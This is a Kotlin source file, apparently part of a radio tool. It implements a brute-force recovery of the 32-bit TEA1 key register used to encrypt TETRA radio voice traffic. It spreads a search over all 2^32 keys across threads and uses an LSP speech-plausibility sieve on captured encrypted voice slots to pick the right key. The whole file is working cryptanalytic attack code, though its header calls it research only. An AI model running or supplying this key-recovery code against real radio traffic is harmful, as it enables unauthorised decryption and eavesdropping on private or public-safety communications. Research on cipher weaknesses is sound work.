package com.rocketgod.mayhem.core.fleet

import java.util.concurrent.Executors
import java.util.concurrent.atomic.AtomicLong

/**
 * TEA1 key-register recovery by multi-slot sieve, receive/research only. Kotlin port of web/src/tea1crack.ts, with
 * the Web Worker pool replaced by a thread pool across the device's cores.
 *
 * With no known plaintext the only discriminator is speech plausibility, far too weak on one frame (a wrong key
 * leaves the decoded LSPs ordered about half the time). The sieve makes it work: AND-gate every register against two
 * captured voice slots (keep only those whose decrypted sub-frames have ordered, mutually close LSP vectors, ~0.3%),
 * then score the survivors across all captured slots and take the one that stays plausible on nearly all of them,
 * with a small miss budget for noisy slots. Validated on web against the ETSI speech sequences.
 */

/** One captured encrypted voice slot: the 274 type-2 bits (still encrypted) and its expanded 64-bit IV register. */
class Tea1Slot(val enc: IntArray, val ivHi: Int, val ivLo: Int)
/** A surviving register and how many slots it missed. */
class Tea1Found(val key: Int, val miss: Int)

/** -1 as an unsigned-32 Long: "no key". A real register can be any 32-bit value, so the no-key sentinel is out of range. */
const val TEA1_NO_KEY = -1L

/** Keystream bytes needed to reach the highest LSP bit (c2 index 249 -> byte 31). */
private const val KS_BYTES = 32
/** Sub-frame A-to-B LSP L1 distance kept as "continuous": the 95th percentile of real adjacent sub-frames. */
private const val CONT_THR = 1.08

/** The c2 bit positions carrying the 26 LSP bits of sub-frame A (even) and B (odd). */
private fun computeLsp(even: Boolean): IntArray {
    val inv = IntArray(138) { -1 }
    val order = TetraSpeech.ORDER
    for (j in order.indices) inv[order[j]] = j
    return IntArray(26) { 2 * inv[it + 1] + (if (even) 0 else 1) }
}
private val LSP_A = computeLsp(true)
private val LSP_B = computeLsp(false)

private fun lspBits(c2: IntArray, idx: IntArray, ks: IntArray): Int {
    var bits = 0
    for (i in 0 until 26) { val ci = idx[i]; bits = (bits shl 1) or (((c2[ci] and 1) xor ((ks[ci ushr 3] ushr (7 - (ci and 7))) and 1)) and 1) }
    return bits
}
private fun ordered(q: DoubleArray): Boolean { for (k in 1 until 10) if (q[k] >= q[k - 1]) return false; return true }

/** Whether register [kr] decrypts [slot] to a plausible speech frame: both sub-frame LSP sets ordered and close. */
private fun slotPlausible(slot: Tea1Slot, kr: Int, ks: IntArray): Boolean {
    tea1Inner(slot.ivHi, slot.ivLo, kr, KS_BYTES, ks)
    val ba = lspBits(slot.enc, LSP_A, ks)
    val qa = TetraAcelp.lsp((ba shr 18) and 0xff, (ba shr 9) and 0x1ff, ba and 0x1ff)
    if (!ordered(qa)) return false
    val bb = lspBits(slot.enc, LSP_B, ks)
    val qb = TetraAcelp.lsp((bb shr 18) and 0xff, (bb shr 9) and 0x1ff, bb and 0x1ff)
    if (!ordered(qb)) return false
    var d = 0.0; for (k in 0 until 10) d += kotlin.math.abs(qa[k] - qb[k])
    return d < CONT_THR
}

/** Build an expanded IV register from TETRA frame numbers. */
fun tea1SlotIv(hn: Int, mn: Int, fn: Int, tn: Int, dir: Int): Tea1Iv = tea1ExpandIv(tetraBuildIv(hn, mn, fn, tn, dir))

/**
 * Run the whole sieve over the key registers [lo, hi): AND-gate on [gate] (two slot indices), then refine the
 * survivors across all [slots]. Returns the keepers, usually none. [onProg] is called with the number of registers
 * done since the last call.
 */
fun tea1SieveRange(
    slots: Array<Tea1Slot>, gate: IntArray, lo: Long, hi: Long, missBudget: Int,
    onProg: ((Long) -> Unit)? = null, progEvery: Long = 1L shl 22,
): List<Tea1Found> {
    val ks = IntArray(KS_BYTES)
    val g0 = slots[gate[0]]; val g1 = slots[gate[1]]
    val found = ArrayList<Tea1Found>()
    var since = 0L
    var kr = lo
    while (kr < hi) {
        val k = kr.toInt()
        if (slotPlausible(g0, k, ks) && slotPlausible(g1, k, ks)) {
            var miss = 0; var ok = true
            for (s in slots) if (!slotPlausible(s, k, ks)) { if (++miss > missBudget) { ok = false; break } }
            if (ok) found.add(Tea1Found(k, miss))
        }
        kr++
        if (onProg != null && ++since >= progEvery) { onProg(since); since = 0 }
    }
    if (onProg != null && since > 0) onProg(since)
    return found
}

/** Of several workers' keepers, the single best register (fewest misses) as an unsigned-32 Long; TEA1_NO_KEY if none. */
fun tea1Best(all: List<Tea1Found>): Long {
    var best = TEA1_NO_KEY; var bestMiss = Int.MAX_VALUE
    for (f in all) if (f.miss < bestMiss) { bestMiss = f.miss; best = f.key.toLong() and 0xFFFFFFFFL }
    return best
}

/**
 * Brute-force the 32-bit key register across [threads] cores. Each worker sieves its slice of the 2^32 space and
 * returns only its keepers, so there is no large transfer. [onProg] reports the overall fraction done (0..1).
 * Returns the recovered register as an unsigned-32 Long, or TEA1_NO_KEY. Blocking; run it off the UI thread.
 */
fun tea1Sieve(slots: Array<Tea1Slot>, missBudget: Int, threads: Int, onProg: ((Double) -> Unit)? = null): Long {
    if (slots.size < 4) return TEA1_NO_KEY
    val keyMax = 1L shl 32
    val gate = intArrayOf(0, 1)
    val pool = Executors.newFixedThreadPool(threads)
    val progress = AtomicLong(0)
    try {
        val futures = (0 until threads).map { w ->
            val lo = keyMax * w / threads
            val hi = if (w == threads - 1) keyMax else keyMax * (w + 1) / threads
            pool.submit<List<Tea1Found>> {
                tea1SieveRange(slots, gate, lo, hi, missBudget, { delta ->
                    val t = progress.addAndGet(delta)
                    onProg?.invoke(t.toDouble() / keyMax)
                })
            }
        }
        val all = ArrayList<Tea1Found>()
        for (f in futures) all.addAll(f.get())
        return tea1Best(all)
    } finally {
        pool.shutdownNow()
    }
}
